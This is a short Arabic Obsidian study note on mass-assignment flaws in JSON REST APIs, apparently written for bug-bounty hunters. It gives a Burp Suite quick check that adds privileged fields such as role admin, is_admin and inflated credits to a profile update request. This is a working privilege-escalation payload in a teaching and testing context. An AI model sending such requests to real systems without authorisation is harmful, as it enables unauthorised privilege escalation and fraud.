> 🧭 **Obsidian Navigation**: [[README|🏠 الرئيسية]] / [[06-api-and-modern-web/README|🚀 واجهات API والويب الحديث]] / [[06-api-and-modern-web/01-rest-api/README|📁 01-rest-api]]

---

# 📦 حقن المعاملات والخصائص في JSON (Mass Assignment)

> **المرحلة**: 06.1 | **الخطورة**: High / Critical | **متوسط المكافأة**: $1,500 - $5,000

---

## ⚡ فحص سريع في 60 ثانية (Burp Suite)
1. افتح طلب تعديل الملف الشخصي: `PUT /api/user/profile`.
2. الطلب الأصلي:
```json
{
  "name": "Ahmed",
  "phone": "0501234567"
}
```
3. أضف حقول النموذج الداخلي في قاعدة البيانات:
```json
{
  "name": "Ahmed",
  "phone": "0501234567",
  "email_verified": true,
  "role": "admin",
  "is_admin": true,
  "plan": "enterprise",
  "credits": 99999
}
```
4. أرسل الطلب، إذا عاد السيرفر بـ `200 OK` واحتفظ بالقيم الجديدة، فالثغرة مؤكدة!
